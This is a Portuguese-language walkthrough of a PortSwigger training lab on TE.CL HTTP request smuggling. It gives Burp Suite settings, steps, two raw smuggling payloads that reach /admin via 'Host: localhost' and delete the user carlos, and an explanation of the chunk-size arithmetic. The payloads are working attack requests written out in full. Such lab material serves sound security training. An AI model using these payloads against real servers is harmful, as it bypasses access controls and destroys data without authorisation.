# Lab 07 — Exploiting HTTP request smuggling to bypass front-end security controls, TE.CL vulnerability

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/request-smuggling/exploiting/lab-bypass-front-end-controls-te-cl  
**Categoria:** HTTP Request Smuggling

## Objetivo
Acessar o painel `/admin` e deletar o usuário `carlos` usando TE.CL smuggling com `Host: localhost`.

## Vulnerabilidade
**TE.CL com bypass de controle de acesso**: O front-end usa Transfer-Encoding (encaminha tudo), o back-end usa Content-Length (lê apenas N bytes). A requisição smugglada dentro do chunk é processada diretamente pelo back-end sem passar pelos controles de acesso do front-end.

## Configuração do Burp Suite
- **Desmarque "Update Content-Length"** no Repeater (crítico — o CL=4 deve ser preservado)
- Protocolo: HTTP/1
- Enviar cada payload **duas vezes**

## Passos para resolver
1. Desmarque "Update Content-Length" no Burp Repeater
2. Envie o Passo 1 (acesso ao admin) duas vezes → segunda resposta mostra painel admin (200 OK)
3. Inspecione os links de delete no HTML retornado
4. Envie o Passo 2 (deletar carlos) duas vezes → lab resolvido

## Payload HTTP Raw

### Passo 1: Acessar /admin com Host: localhost (enviar DUAS vezes)
```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked

71
POST /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
x=1

0

```

### Passo 2: Deletar carlos (enviar DUAS vezes)
```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked

87
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
x=1

0

```

## Por que funciona
- **Front-end (usa TE):** processa os chunks (`71` e `0`), encaminha tudo ao back-end sem verificar o conteúdo interno
- **Back-end (usa CL=4):** lê apenas `71\r\n` (4 bytes), considera a requisição externa completa
- O conteúdo do chunk (`POST /admin HTTP/1.1\r\nHost: localhost...`) fica no socket
- Back-end processa `POST /admin` com `Host: localhost` → acesso privilegiado concedido

**Cálculo dos tamanhos hex:**
- `71` hex = 113 bytes — tamanho do bloco smugglado no Passo 1
- `87` hex = 135 bytes — tamanho do bloco smugglado no Passo 2
- Recalcule contando exatamente os bytes do seu payload (incluindo `\r\n` de cada linha)
